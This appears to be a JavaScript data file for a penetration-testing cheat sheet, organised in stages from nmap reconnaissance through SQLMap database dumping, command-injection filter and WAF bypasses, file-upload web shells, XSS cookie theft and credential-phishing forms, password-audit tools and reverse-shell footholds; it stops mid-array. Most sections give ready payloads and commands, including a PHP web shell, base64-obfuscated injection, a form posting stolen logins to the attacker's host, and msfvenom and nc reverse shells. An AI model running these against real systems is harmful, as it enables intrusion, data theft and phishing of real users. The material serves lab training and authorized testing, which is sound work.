const resources = {
  "nmap": {
    "name": "Nmap Reference Guide",
    "url": "https://nmap.org/book/man.html"
  },
  "httpBasic": {
    "name": "RFC 7617 — HTTP Basic authentication",
    "url": "https://www.rfc-editor.org/info/rfc7617/"
  },
  "ftpProtocol": {
    "name": "RFC 959 — File Transfer Protocol",
    "url": "https://www.rfc-editor.org/info/rfc959/"
  },
  "ssManual": {
    "name": "ss(8) — Linux socket statistics",
    "url": "https://man7.org/linux/man-pages/man8/ss.8.html"
  },
  "netstatManual": {
    "name": "netstat(8) — Linux network statistics",
    "url": "https://man7.org/linux/man-pages/man8/netstat.8.html"
  },
  "sshManual": {
    "name": "OpenSSH client manual",
    "url": "https://man.openbsd.org/ssh"
  },
  "authDefense": {
    "name": "OWASP Authentication Cheat Sheet",
    "url": "https://cheatsheetseries.owasp.org/cheatsheets/Authentication_Cheat_Sheet.html"
  },
  "sqlmap": {
    "name": "SQLMap — user manual",
    "url": "https://github.com/sqlmapproject/sqlmap/wiki/Usage"
  },
  "gtfobins": {
    "name": "GTFOBins — Unix binaries for privilege escalation",
    "url": "https://gtfobins.github.io/"
  },
  "hacktricksPrivesc": {
    "name": "HackTricks — Linux Privilege Escalation",
    "url": "https://book.hacktricks.xyz/linux-hardening/privilege-escalation"
  },
  "baronSamedit": {
    "name": "CVE-2021-3156 — Sudo heap overflow (Baron Samedit)",
    "url": "https://www.sudo.ws/security/advisories/unescape_overflow/"
  },
  "sudoBypass": {
    "name": "CVE-2019-14287 — Sudo runas -1 bypass",
    "url": "https://www.sudo.ws/security/advisories/minus_1_uid/"
  },
  "pwnkit": {
    "name": "CVE-2021-4034 — pkexec (PwnKit)",
    "url": "https://www.qualys.com/2022/01/25/cve-2021-4034/pwnkit.txt"
  },
  "dirtyPipe": {
    "name": "CVE-2022-0847 — Dirty Pipe",
    "url": "https://dirtypipe.cm4all.com/"
  },
  "payloadsCmdi": {
    "name": "PayloadsAllTheThings — Command Injection",
    "url": "https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/Command%20Injection"
  },
  "owaspCmdi": {
    "name": "OWASP — OS Command Injection Defense Cheat Sheet",
    "url": "https://cheatsheetseries.owasp.org/cheatsheets/OS_Command_Injection_Defense_Cheat_Sheet.html"
  },
  "payloadsUpload": {
    "name": "PayloadsAllTheThings — Upload Insecure Files",
    "url": "https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/Upload%20Insecure%20Files"
  },
  "owaspUpload": {
    "name": "OWASP — File Upload Cheat Sheet",
    "url": "https://cheatsheetseries.owasp.org/cheatsheets/File_Upload_Cheat_Sheet.html"
  },
  "portswiggerXss": {
    "name": "PortSwigger — Cross-site scripting",
    "url": "https://portswigger.net/web-security/cross-site-scripting"
  },
  "payloadsXss": {
    "name": "PayloadsAllTheThings — XSS Injection",
    "url": "https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/XSS%20Injection"
  }
};

const stages = [
  {
    "id": "reconnaissance",
    "title": "01 — Reconnaissance",
    "purpose": "Discover live hosts, exposed ports and the services behind them.",
    "when": "Start with an authorized scope. Find which hosts are up, then all their ports, then identify the services and versions on the ports you found.",
    "references": [
      "nmap"
    ],
    "commands": [],
    "sections": [
      {
        "id": "nmap-checks",
        "title": "Nmap",
        "purpose": "Network discovery and service identification, in order: live hosts, all ports, service versions.",
        "commands": [
          {
            "id": "nmap-host-discovery",
            "title": "Discover live hosts on the subnet",
            "code": "nmap -sn <network>/24",
            "when": "First step on a new subnet, before scanning any single host.",
            "description": "-sn disables port scanning and only performs host discovery (ping sweep), listing the hosts that answer so you know which targets are up. Example: nmap -sn 10.129.0.0/24."
          },
          {
            "id": "tcp-complet",
            "title": "Discover all TCP ports",
            "code": "nmap -p- -T4 --min-rate=2000 <target>",
            "when": "Once you have a live host, enumerate every open TCP port before probing services.",
            "description": "Checks all 65535 TCP ports with faster timings and a requested minimum of 2,000 packets per second."
          },
          {
            "id": "nmap-services",
            "title": "Identify services and versions",
            "code": "nmap -sC -sV -p <port list> <target>",
            "when": "Last step: run against only the ports the full scan reported open.",
            "description": "Runs the default NSE scripts (-sC) and version probes (-sV) against the comma-separated ports you found."
          },
          {
            "id": "nmap-version-all",
            "title": "Investigate an unidentified service",
            "code": "nmap -sV --version-all -p <port> <target>",
            "when": "Use when the first scan leaves a service unidentified.",
            "description": "Tries all version-detection probes on the selected port."
          },
          {
            "id": "workflow-udp",
            "title": "Check the 20 most common UDP ports",
            "code": "sudo nmap -sU --top-ports 20 <target>",
            "when": "Use when the host is expected to expose UDP services.",
            "description": "Checks the 20 UDP ports ranked most common by Nmap."
          },
          {
            "id": "nmap-no-discovery",
            "title": "Scan a known host that does not answer discovery",
            "code": "nmap -Pn -n -sC -sV <target>",
            "when": "Use when you have confirmed the test host is online but it does not reply to ping.",
            "description": "Skips host discovery and DNS resolution, then runs default scripts and version checks."
          }
        ]
      },
      {
        "id": "nmap-advanced",
        "title": "Operating System Identification",
        "purpose": "Compare operating system fingerprints with the authorized host inventory.",
        "commands": [
          {
            "id": "nmap-os",
            "title": "Estimate the operating system",
            "code": "sudo nmap -O --osscan-guess <target>",
            "when": "Use when you need to compare a network fingerprint with the host inventory.",
            "description": "Reports likely OS matches."
          }
        ]
      }
    ]
  },
  {
    "id": "ssh-ftp-clients",
    "title": "02 — Services",
    "purpose": "Connect with authorized credentials and interpret common protocol responses.",
    "when": "Use your own servers or designated training services. Prefer encrypted SSH/SFTP for sensitive transfers.",
    "references": [
      "sshManual",
      "ftpProtocol"
    ],
    "commands": [],
    "sections": [
      {
        "id": "ssh-service",
        "title": "SSH",
        "purpose": "Authorized SSH client usage and host identity verification.",
        "commands": [
          {
            "id": "ssh-client",
            "title": "Connect to an authorized SSH service",
            "code": "ssh -p <port> <user>@<host>",
            "description": "<user> is an account you are authorized to use; <host> is your server hostname or IP address. SSH normally uses TCP port 22; -p selects a non-default port. Omit -p when using the default port. A connection to the wrong port may time out or be refused. Verify the server host key before accepting it."
          },
          {
            "id": "ssh-host-key",
            "title": "Understand SSH host identity warnings",
            "code": "ssh-keygen -F <host>",
            "description": "-F searches known_hosts for the specified host. For a non-default port, use the known_hosts format [host]:port. Verify a new or changed host fingerprint with a trusted source; do not blindly accept unexpected keys."
          }
        ]
      },
      {
        "id": "ftp-client-commands",
        "title": "FTP",
        "purpose": "FTP client usage, directory navigation, approved transfers and protocol responses.",
        "commands": [
          {
            "id": "ftp-help",
            "title": "Consult FTP client help",
            "code": "man ftp",
            "description": "Client options vary. The observed client rejects ftp -h and advertises ftp -? instead. Inside an FTP session, help lists supported interactive commands."
          },
          {
            "id": "ftp-client",
            "title": "Open an authorized FTP session",
            "code": "ftp <host>",
            "description": "Connect to your FTP server with approved credentials. FTP control normally uses TCP port 21. Traditional FTP does not encrypt credentials or file contents; prefer SFTP or FTPS when appropriate."
          },
          {
            "id": "ftp-list",
            "title": "List remote files",
            "code": "ls",
            "description": "Lists files in the current remote directory."
          },
          {
            "id": "ftp-get",
            "title": "Download an authorized file",
            "code": "get <remote-file> [local-file]",
            "description": "<remote-file> is the approved source file; optional [local-file] specifies the destination filename on your computer. Only retrieve files you have permission to access."
          },
          {
            "id": "ftp-pwd",
            "title": "Show remote working directory",
            "code": "pwd",
            "description": "Prints the current remote directory."
          },
          {
            "id": "ftp-cd",
            "title": "Change remote directory",
            "code": "cd <remote-directory>",
            "description": "Changes the current directory on the FTP server."
          },
          {
            "id": "ftp-lcd",
            "title": "Change local directory",
            "code": "lcd <local-directory>",
            "description": "Changes the working directory on your own computer, used for local file transfers."
          },
          {
            "id": "ftp-exit",
            "title": "Close the FTP session",
            "code": "exit",
            "description": "Closes the client session when supported. quit or bye are common alternatives."
          },
          {
            "id": "ftp-reply-codes",
            "title": "Interpret FTP response codes",
            "code": "220 / 230 / 331 / 200 / 229 / 150 / 226 / 221 / 530 / 550",
            "description": "220 service ready; 230 logged in; 331 password required (does not prove an account exists); 200 command successful; 229 extended passive mode; 150 transfer starting; 226 transfer completed; 221 control connection closing; 530 not logged in; 550 requested file unavailable or access denied. Reply classes: 1xx preliminary, 2xx success, 3xx intermediate, 4xx temporary failure, 5xx permanent failure."
          }
        ]
      }
    ]
  },
  {
    "id": "web-sql-injection",
    "title": "03 — Web Exploitation (SQL Injection)",
    "purpose": "Detect and exploit SQL injection with SQLMap, then enumerate and extract the database.",
    "when": "Use only against web applications in your authorized scope. Workflow: point SQLMap at the injectable parameter, confirm the injection, then enumerate from databases down to rows.",
    "references": [
      "sqlmap"
    ],
    "commands": [],
    "sections": [
      {
        "id": "sqlmap-detect",
        "title": "Detection & request input",
        "purpose": "Give SQLMap the request and let it find the injection point.",
        "commands": [
          {
            "id": "sqlmap-url",
            "title": "Test a GET parameter",
            "code": "sqlmap -u \"http://<target>/page.php?id=1\" --batch",
            "when": "First try when the injectable value is in the URL query string.",
            "description": "--batch answers all prompts with the defaults, so SQLMap runs unattended. It probes the parameter and reports which injection types work."
          },
          {
            "id": "sqlmap-post",
            "title": "Test a POST parameter",
            "code": "sqlmap -u \"http://<target>/login.php\" --data \"uid=1&name=test\" --batch",
            "description": "--data supplies the POST body. Mark the exact parameter to test with * (uid=1*) or name it with -p uid."
          },
          {
            "id": "sqlmap-request-file",
            "title": "Replay a captured request",
            "code": "sqlmap -r req.txt --batch",
            "when": "Best option for complex requests: capture in Burp (Copy to file) or browser (Copy as cURL).",
            "description": "-r loads a full raw HTTP request from a file, including headers, cookies and body, so SQLMap tests it exactly as the browser sent it. SQLMap auto-detects JSON/XML bodies."
          },
          {
            "id": "sqlmap-techniques",
            "title": "Injection types — BEUSTQ",
            "code": "--technique=BEUSTQ",
            "description": "The six techniques SQLMap can use (default = all). B Boolean-based blind (true/false, ~1 req per char); E Error-based (data leaks in the SQL error, fast); U UNION query-based (results appended to the page, fastest); S Stacked queries (a second statement, needs DBMS support); T Time-based blind (reads response delay, slowest); Q Inline queries. Speed order: UNION > Error > Boolean > Time."
          }
        ]
      },
      {
        "id": "sqlmap-enumerate",
        "title": "Database enumeration",
        "purpose": "Descend from the current context down to table rows.",
        "commands": [
          {
            "id": "sqlmap-recon",
            "title": "Fingerprint the database context",
            "code": "sqlmap -u \"<URL>\" --banner --current-user --current-db --is-dba",
            "when": "Right after confirming the injection, to know the DBMS, the user and whether you have DBA rights.",
            "description": "Returns the DBMS banner, the current user and database, and whether that user is a database administrator (opens the OS-exploitation options below)."
          },
          {
            "id": "sqlmap-tables",
            "title": "List tables of a database",
            "code": "sqlmap -u \"<URL>\" --tables -D <db>",
            "description": "-D selects the database. Lists its tables so you can pick a target."
          },
          {
            "id": "sqlmap-dump",
            "title": "Dump a table",
            "code": "sqlmap -u \"<URL>\" --dump -T <table> -D <db>",
            "description": "Extracts the rows of the chosen table. Add -C col1,col2 for specific columns, --where=\"name LIKE 'a%'\" to filter, or --start/--stop to limit rows on large tables."
          },
          {
            "id": "sqlmap-schema-search",
            "title": "Map the schema or search for a keyword",
            "code": "sqlmap -u \"<URL>\" --schema --search -T user",
            "description": "--schema lists every table and column across databases; --search -T <kw> / -C <kw> finds tables or columns whose name matches a keyword (e.g. user, pass). Useful to locate credentials fast."
          },
          {
            "id": "sqlmap-dumpall",
            "title": "Dump everything (user data only)",
            "code": "sqlmap -u \"<URL>\" --dump-all --exclude-sysdbs --batch",
            "when": "Use when you want the whole application data set without the DBMS system databases.",
            "description": "Dumps all databases except the built-in system ones. SQLMap auto-detects password hashes and offers to crack them (31 hash types, built-in wordlist)."
          }
        ]
      },
      {
        "id": "sqlmap-bypass-os",
        "title": "Bypass & OS exploitation",
        "purpose": "Get past basic protections and, with DBA rights, reach the file system.",
        "commands": [
          {
            "id": "sqlmap-waf",
            "title": "Evade a WAF / basic protections",
            "code": "sqlmap -u \"<URL>\" --random-agent --tamper=between,randomcase --batch",
            "description": "--random-agent hides SQLMap's default User-Agent; --tamper applies payload-rewriting scripts (list them with --list-tampers). Related: --csrf-token=\"name\" for anti-CSRF fields, --randomize=uid, --chunked."
          },
          {
            "id": "sqlmap-file-read",
            "title": "Read a server file (DBA)",
            "code": "sqlmap -u \"<URL>\" --file-read \"/etc/passwd\" --batch",
            "when": "Requires --is-dba to return True.",
            "description": "Reads a file from the database server through the injection. Retrieved files land in ~/.sqlmap/output/<target>/files/."
          },
          {
            "id": "sqlmap-os-shell",
            "title": "Get an OS shell (DBA)",
            "code": "sqlmap -u \"<URL>\" --os-shell --technique=E",
            "when": "Requires DBA rights; error-based is the most reliable technique for this.",
            "description": "Attempts to write a stager and open an interactive OS command shell on the database server. --file-write / --file-dest can instead drop a web shell into the web root."
          }
        ]
      }
    ]
  },
  {
    "id": "web-command-injection",
    "title": "04 — Web Exploitation (Command Injection)",
    "purpose": "Execute OS commands through an unsanitized input, then peel back blacklist and WAF filters one layer at a time.",
    "when": "When a web input feeds a system command (ping, DNS lookup, file creation, conversion). Confirm execution with an operator, then bypass each filter in turn: operator, space, slash, blacklisted command.",
    "references": [
      "payloadsCmdi",
      "owaspCmdi"
    ],
    "commands": [],
    "sections": [
      {
        "id": "cmdi-inject",
        "title": "Operators & injection",
        "purpose": "Append your own command to the one the server intended to run.",
        "commands": [
          {
            "id": "cmdi-operators",
            "title": "Injection operators",
            "code": "127.0.0.1; whoami      # ;  \\n  &  &&  |  ||",
            "when": "Confirm the injection first; the new-line is the operator most often left out of a blacklist.",
            "description": "A semicolon and a new-line (\\n) always run both commands. & runs the first in the background then the second; && runs the second only if the first succeeds. | pipes the first command's output into the second (handy to hide the original ping output); || runs the second only if the first fails. Windows cmd.exe accepts & && | || but not the semicolon; PowerShell also accepts it."
          },
          {
            "id": "cmdi-url-encode",
            "title": "URL-encode the operators (Burp Ctrl+U)",
            "code": "%0a=\\n   %09=tab   %20=space   %26=&   %3b=;   %7c=|",
            "when": "Sending the payload inside an HTTP parameter.",
            "description": "Special characters must be URL-encoded or the web server reads them at the HTTP layer before the shell does (a raw & splits parameters, not commands). In Burp, select ONLY the value after the = and press Ctrl+U; never encode the = of the parameter itself or the parameter loses its value."
          },
          {
            "id": "cmdi-functions",
            "title": "Vulnerable sink functions",
            "code": "PHP: system exec shell_exec passthru popen\nNodeJS: child_process.exec",
            "description": "Spot these in a code review: user input reaching them unsanitized is command injection. NodeJS child_process.spawn does not use a shell by default, so the semicolon usually does nothing there. Command injection runs OS commands; code injection (e.g. PHP eval) runs language code."
          }
        ]
      },
      {
        "id": "cmdi-space",
        "title": "Bypass blacklisted spaces",
        "purpose": "Separate arguments when the space character itself is filtered.",
        "commands": [
          {
            "id": "cmdi-tab",
            "title": "Tab instead of space",
            "code": "ip=127.0.0.1%0als%09-la",
            "description": "%09 (tab) separates arguments exactly like a space on both Linux and Windows. Here %0a is the separator (new-line) and %09 replaces the space between ls and -la."
          },
          {
            "id": "cmdi-ifs",
            "title": "${IFS} instead of space",
            "code": "ip=127.0.0.1%0als${IFS}-la",
            "description": "The IFS environment variable defaults to space and tab, so ${IFS} expands to a separator wherever a space is needed."
          },
          {
            "id": "cmdi-brace",
            "title": "Brace expansion",
            "code": "ip=127.0.0.1%0a{ls,-la}",
            "description": "Bash brace expansion inserts spaces between comma-separated items, so {ls,-la} runs ls -la. Bash only: /bin/sh (dash) does not expand braces, so this fails when the sink shell is not bash."
          }
        ]
      },
      {
        "id": "cmdi-chars",
        "title": "Bypass blacklisted characters",
        "purpose": "Rebuild filtered characters such as / and ; from shell variables.",
        "commands": [
          {
            "id": "cmdi-varsub",
            "title": "Slash and semicolon from env vars",
            "code": "${PATH:0:1}         # /\n${LS_COLORS:10:1}   # ;",
            "description": "Substring expansion ${VAR:offset:length} pulls one character out of a variable. ${PATH:0:1} is / (PATH starts with /usr...), and ${LS_COLORS:10:1} is a semicolon. Lets you write paths and operators without typing the blacklisted character."
          },
          {
            "id": "cmdi-shift",
            "title": "Character shifting (tr)",
            "code": "$(tr '!-}' '\"-~'<<<'[')",
            "description": "When even the backslash is filtered, produce it at runtime by shifting a neighbouring ASCII character with tr (here [ becomes a backslash). From PayloadsAllTheThings."
          }
        ]
      },
      {
        "id": "cmdi-commands",
        "title": "Bypass blacklisted commands",
        "purpose": "Break up a blacklisted command name so the filter misses it but the shell still runs it.",
        "commands": [
          {
            "id": "cmdi-quotes",
            "title": "Insert quotes",
            "code": "w'h'o'am'i\nw\"h\"o\"am\"i",
            "description": "Empty quotes between letters are stripped by the shell before execution, so the process runs whoami while the literal string never appears in the request. Do not mix the two quote types in one word."
          },
          {
            "id": "cmdi-backslash",
            "title": "Backslash and $@",
            "code": "w\\hoami\nwho$@ami",
            "description": "A backslash before a normal character is ignored by the shell, and $@ expands to nothing. Both split the word for the filter while the shell still runs whoami."
          },
          {
            "id": "cmdi-caret",
            "title": "Caret (Windows)",
            "code": "who^ami",
            "description": "On Windows cmd.exe the caret is the escape character and is removed at runtime, the equivalent of the Linux quote and backslash tricks."
          }
        ]
      },
      {
        "id": "cmdi-obfuscation",
        "title": "Advanced obfuscation",
        "purpose": "Transform the whole command to slip past stronger filters and WAFs.",
        "commands": [
          {
            "id": "cmdi-case",
            "title": "Case manipulation",
            "code": "$(tr \"[A-Z]\" \"[a-z]\"<<<\"WhOaMi\")",
            "description": "Send the command in mixed case and lower-case it at runtime with tr. Windows commands are already case-insensitive, so WhoAmI works as-is there."
          },
          {
            "id": "cmdi-reverse",
            "title": "Reversed command",
            "code": "$(rev<<<'imaohw')",
            "description": "Store the command reversed and flip it back with rev at runtime, so the real word never appears in the request."
          },
          {
            "id": "cmdi-base64",
            "title": "Base64-encoded command",
            "code": "bash<<<$(base64 -d<<<d2hvYW1p)",
            "description": "Encode the command (echo -n whoami | base64 gives d2hvYW1p), then decode and pipe it into bash at runtime. Defeats filters that match the command text directly."
          },
          {
            "id": "cmdi-tools",
            "title": "Obfuscation tools & WAF detection",
            "code": "wafw00f <url>        # fingerprint the WAF\nBashfuscator / Invoke-DOSfuscation",
            "description": "wafw00f identifies the WAF so you know what to evade. Bashfuscator (Linux) and DOSfuscation (Windows) generate obfuscated one-liners automatically when the manual tricks are not enough."
          }
        ]
      },
      {
        "id": "cmdi-prevention",
        "title": "Prevention",
        "purpose": "How to close the bug for the report and the fix.",
        "commands": [
          {
            "id": "cmdi-prevent",
            "title": "Validate input, avoid the shell",
            "code": "filter_var($ip, FILTER_VALIDATE_IP)\npreg_replace('/[^A-Za-z0-9.]/', '', $in)   # whitelist",
            "description": "Validate against a strict type (an IP with FILTER_VALIDATE_IP) or a whitelist of allowed characters, never a blacklist. Prefer language APIs over shell calls (escapeshellarg/escapeshellcmd, or drop system() entirely). Add a WAF such as ModSecurity or Cloudflare as defence in depth."
          }
        ]
      }
    ]
  },
  {
    "id": "web-file-upload",
    "title": "05 — Web Exploitation (File Upload)",
    "purpose": "Upload executable code for RCE, or abuse a limited uploader (SVG/XML) to read server files.",
    "when": "When the app accepts a file. RCE needs three things at once: the file is accepted, you can reach its URL, and the server executes it instead of serving it.",
    "references": [
      "payloadsUpload",
      "owaspUpload"
    ],
    "commands": [],
    "sections": [
      {
        "id": "upload-shells",
        "title": "Web shell & reverse shell",
        "purpose": "The payloads you upload once an executable file gets through.",
        "commands": [
          {
            "id": "upload-webshell",
            "title": "PHP web shell",
            "code": "<?php system($_REQUEST['cmd']); ?>",
            "when": "Once an executable file lands somewhere you can browse to.",
            "description": "Upload it, then call it with ?cmd=id (e.g. /uploads/shell.php?cmd=cat%20/flag.txt). $_REQUEST catches both GET and POST. Always confirm execution with curl: the browser caches images and may hide the <?php ?> tags."
          },
          {
            "id": "upload-revshell",
            "title": "PHP reverse shell",
            "code": "cp /usr/share/webshells/php/php-reverse-shell.php shell.phar\n# set $ip (tun0) and $port inside, catch with: nc -nvlp <port>",
            "description": "pentestmonkey's shell is more reliable than msfvenom's php/reverse_php, which executes but often does not call back. Edit the IP/port inside the file (lines 49-50) before uploading, start the listener, then browse to the file to fire it."
          }
        ]
      },
      {
        "id": "upload-bypass",
        "title": "Bypass upload filters",
        "purpose": "Get a forbidden extension or content past the validation.",
        "commands": [
          {
            "id": "upload-client",
            "title": "Client-side bypass",
            "code": "# Burp: change filename=\"shell.php\" in POST /upload.php\n# or DevTools: delete onchange=\"checkFile(this)\"",
            "description": "If the error appears instantly with no network request, the validation is front-end only. Intercept the upload in Burp and rename the file, or remove the JS validation handler in the inspector."
          },
          {
            "id": "upload-blacklist",
            "title": "Blacklisted extensions",
            "code": "shell.phar     shell.phtml",
            "description": "On default Apache/PHP only .php, .phar and .phtml execute (FilesMatch .+\\.ph(ar|p|tml)$). If .php is blocked, .phar is the usual key. Passing the filter (file uploaded) is not the same as executing: test with curl. When fuzzing in Burp Intruder, group results by the response MESSAGE, not the exact length."
          },
          {
            "id": "upload-whitelist",
            "title": "Whitelist / double extension",
            "code": "shell.jpg.php        # double extension\nshell.php.jpg        # reverse double extension\nshell.jpg.phar       # strict Apache: must END in an exec ext",
            "description": "A whitelist regex without an end anchor ($) only checks that the name contains an allowed extension. Double extension works when the server executes on the LAST extension; reverse double extension abuses a misconfigured Apache that executes on an earlier one. If Apache is strict, the file must end in an executable extension."
          },
          {
            "id": "upload-type",
            "title": "Content-Type & magic bytes",
            "code": "Content-Type: image/jpeg     # change the file's MIME\nGIF8;                        # magic bytes, before <?php",
            "description": "Two separate checks. Change the uploaded file's Content-Type header to an allowed MIME, and/or prepend image magic bytes (GIF8 for GIF) so a content-sniff passes while the PHP below still runs."
          }
        ]
      },
      {
        "id": "upload-limited",
        "title": "Limited uploads — SVG XXE",
        "purpose": "When only images or XML are allowed, pivot to XXE file read.",
        "commands": [
          {
            "id": "upload-svg-flag",
            "title": "SVG XXE — read a file",
            "code": "<?xml version=\"1.0\" encoding=\"UTF-8\"?>\n<!DOCTYPE svg [ <!ENTITY xxe SYSTEM \"file:///flag.txt\"> ]>\n<svg>&xxe;</svg>",
            "description": "An SVG is XML, so a vulnerable parser resolves external entities. Upload this to read any file the web user can; the content appears where the SVG is rendered."
          },
          {
            "id": "upload-svg-source",
            "title": "SVG XXE — read PHP source",
            "code": "<!ENTITY xxe SYSTEM \"php://filter/convert.base64-encode/resource=upload.php\">",
            "description": "Reading a .php file directly would execute it. The php://filter base64 wrapper returns the source encoded instead; decode it locally with base64 -d."
          }
        ]
      }
    ]
  },
  {
    "id": "web-xss",
    "title": "06 — Web Exploitation (XSS)",
    "purpose": "Inject JavaScript that runs in a victim's browser to steal cookies, deface, or phish.",
    "when": "When your input is reflected into the page. Find where it lands (View Source / Ctrl+U), then adapt the payload to that exact context.",
    "references": [
      "portswiggerXss",
      "payloadsXss"
    ],
    "commands": [],
    "sections": [
      {
        "id": "xss-discovery",
        "title": "Types & discovery",
        "purpose": "Classify the XSS and find a working reflection.",
        "commands": [
          {
            "id": "xss-types",
            "title": "The three types",
            "code": "stored  |  reflected  |  DOM-based",
            "description": "Stored: payload saved server-side (DB) and served to every visitor, the most dangerous. Reflected: payload echoed straight back in the HTTP response, needs the victim to open a crafted link. DOM-based: never reaches the server; JS reads a source (location.hash, document.URL) and writes it to a sink (innerHTML, eval) in the browser."
          },
          {
            "id": "xss-discover",
            "title": "Discovery with XSStrike",
            "code": "python xsstrike.py -u \"http://target/?p=val&q=val\"",
            "when": "Quote the whole URL or the shell splits & into background jobs.",
            "description": "Tests each parameter and reports reflections and working payloads. Passive scanning reads the front-end JS for dangerous sinks; always confirm a hit by hand in the browser since false positives are common. XSS is not only in form fields: headers like User-Agent or Cookie can be reflected too."
          },
          {
            "id": "xss-probe",
            "title": "Proof-of-concept payloads",
            "code": "<script>alert(document.cookie)</script>\n\"><img src=x onerror=alert(document.cookie)>",
            "description": "Start with a context-appropriate probe. The <img onerror> form fires when the broken image fails to load and works in many contexts where <script> is stripped. Swap window.origin for document.cookie to show the session cookie."
          }
        ]
      },
      {
        "id": "xss-exploit",
        "title": "Exploitation",
        "purpose": "Turn a confirmed XSS into defacing or credential theft.",
        "commands": [
          {
            "id": "xss-deface",
            "title": "Defacing (stored)",
            "code": "<script>document.title='Hacked'</script>\n<script>document.body.style.background='#000'</script>\n<script>document.body.innerHTML='<h1>Owned</h1>'</script>",
            "description": "Stored XSS changes the page for every visitor. innerHTML on the whole body replaces the visible content; inject it last if you combine several payloads, since it can wipe the earlier ones."
          },
          {
            "id": "xss-phish",
            "title": "Phishing form injection",
            "code": "document.write('<form action=http://TUN0:PORT><input name=username><input type=password name=password><input type=submit value=Login></form>');document.getElementById('urlform').remove();",
            "when": "Reflected XSS on a page that renders your input as HTML.",
            "description": "Write a fake login form pointing at your host and remove the original input (comment out the rest with an HTML comment) so the page looks legit. Catch the creds with nc -lvnp PORT, or a small PHP script that logs them and redirects to the real login so the victim notices nothing."
          }
        ]
      }
    ]
  },
  {
    "id": "login-authentication",
    "title": "07 — Authentication Testing",
    "purpose": "Recognize authentication mechanisms, audit signals and limitations of password testing tools.",
    "when": "Use only in isolated training labs or an explicitly approved authentication audit. Use synthetic accounts and respect lockout and request limits.",
    "references": [
      "httpBasic",
      "authDefense"
    ],
    "commands": [],
    "sections": [
      {
        "id": "hydra-overview",
        "title": "Hydra",
        "purpose": "Tool overview and installed-version help.",
        "commands": [
          {
            "id": "hydra-help",
            "title": "Hydra — built-in help",
            "code": "hydra -h",
            "description": "Displays installed-version help. Hydra is a protocol-aware password-audit tool; its configuration distinguishes account inputs, password inputs, service selection, port and stopping behavior. Review authorization and test constraints before any use."
          }
        ]
      },
      {
        "id": "medusa-overview",
        "title": "Medusa",
        "purpose": "Recognize module-based password auditing and concurrency risks.",
        "commands": [
          {
            "id": "medusa-help",
            "title": "Medusa — built-in help",
            "code": "man medusa",
            "description": "Consult the installed manual. Unlike Hydra, Medusa uses -h for a hostname, not help. -V (uppercase) displays the version; -v expects an argument. Medusa is a modular parallel login-audit tool. SSH, FTP and HTTP modules correspond to different authentication protocols. Configuration includes service selection, account inputs and concurrency; simultaneous attempts can trigger account lockouts and overload services."
          },
          {
            "id": "hydra-medusa-compare",
            "title": "Hydra vs Medusa",
            "code": "Hydra / Medusa",
            "description": "Both are network authentication audit tools. Hydra has broad protocol coverage and dedicated web form support; Medusa uses a modular concurrent architecture. Supported features vary by version. Neither tool can guarantee that reported credentials are valid without independent verification."
          }
        ]
      },
      {
        "id": "http-authentication",
        "title": "HTTP Authentication",
        "purpose": "HTTP Basic challenges and form-based authentication concepts.",
        "commands": [
          {
            "id": "http-basic-concept",
            "title": "HTTP Basic authentication",
            "code": "WWW-Authenticate: Basic",
            "description": "The server can challenge a client with HTTP 401 and a Basic realm. Credentials are Base64-encoded, not encrypted by Basic itself. TLS is required to protect credentials in transit.",
            "when": "Identify the authentication mechanism and check that HTTPS and access controls are correctly configured."
          },
          {
            "id": "http-form-concept",
            "title": "Hydra — http-post-form concept",
            "code": "http-post-form",
            "description": "Module associated with HTTP POST login forms. Form-based login differs from HTTP Basic: application fields, sessions and response behavior determine the authentication outcome. USER/PASS template markers represent account and password inputs; success and failure conditions are response classifications, not proof of authentication.",
            "when": "Understand how application-level authentication differs from protocol challenges; use controlled test accounts to validate the application."
          }
        ]
      },
      {
        "id": "result-interpretation",
        "title": "Result Interpretation",
        "purpose": "Recognize response codes, rate limits and false positives.",
        "commands": [
          {
            "id": "auth-result-validation",
            "title": "Authentication results and false positives",
            "code": "401 / 403 / 429 / 5xx",
            "description": "401 indicates missing or invalid authentication; 403 means access is refused; 429 indicates rate limiting; 5xx indicates a server error. A 200 or redirect alone does not establish a successful login. Generic errors, redirects, expired sessions and lockouts can make automated results unreliable. Confirm findings using a known test account, server logs and authorized application checks."
          }
        ]
      }
    ]
  },
  {
    "id": "foothold-access",
    "title": "08 — Access & Foothold",
    "purpose": "Move files to and from the target and catch a shell once you have code execution.",
    "when": "After you have a way to run commands on the target (web shell, deployed app, service). Serve a file from your machine, pull it onto the target, and catch any reverse shell.",
    "references": [
      "gtfobins"
    ],
    "commands": [],
    "sections": [
      {
        "id": "file-transfer-target",
        "title": "File transfer to the target",
        "purpose": "Host a file on your attacker box and download it on the compromised host.",
        "commands": [
          {
            "id": "http-server",
            "title": "Serve files from your attacker box",
            "code": "python3 -m http.server 8000",
            "when": "Run in the directory that holds the file you want to deliver (exploit, script, binary).",
            "description": "Starts a simple HTTP server on port 8000 exposing the current directory, so the target can fetch files from http://<your-ip>:8000/<file>."
          },
          {
            "id": "wget-pull",
            "title": "Pull the file onto the target",
            "code": "wget http://<your-ip>:8000/<file> -O /tmp/<file>",
            "description": "Downloads the file served above into a writable directory such as /tmp. Use curl -o /tmp/<file> http://... if wget is absent. Then chmod +x /tmp/<file> for a binary."
          }
        ]
      },
      {
        "id": "reverse-shells",
        "title": "Reverse shells",
        "purpose": "Generate a payload and catch the connection back.",
        "commands": [
          {
            "id": "nc-listener",
            "title": "Start a listener",
            "code": "nc -nvlp 4444",
            "when": "Start this before triggering any reverse shell or payload.",
            "description": "-n no DNS, -v verbose, -l listen, -p port. Waits on port 4444 for the target to connect back. Match this port to the LPORT in your payload."
          },
          {
            "id": "msfvenom-war",
            "title": "Build a JSP reverse-shell WAR (Tomcat)",
            "code": "msfvenom -p java/jsp_shell_reverse_tcp LHOST=<your-ip> LPORT=4444 -f war -o shell.war",
            "when": "Use against a Tomcat Manager where you have deploy rights.",
            "description": "Generates a WAR containing a JSP reverse shell. Deploy it through the Tomcat Manager (/manager/html), then browse the deployed app to trigger the callback into your nc listener."
          },
          {
            "id": "shell-upgrade",
            "title": "Upgrade a dumb shell to a PTY",
            "code": "python3 -c 'import pty; pty.spawn(\"/bin/bash\")'",
            "when": "Right after catching a raw reverse shell, to get job control, tab-completion and a usable prompt.",
            "description": "Spawns a pseudo-terminal. Follow with Ctrl-Z, then stty raw -echo; fg, then export TERM=xterm for a fully interactive shell."
          }
        ]
      }
    ]
  },
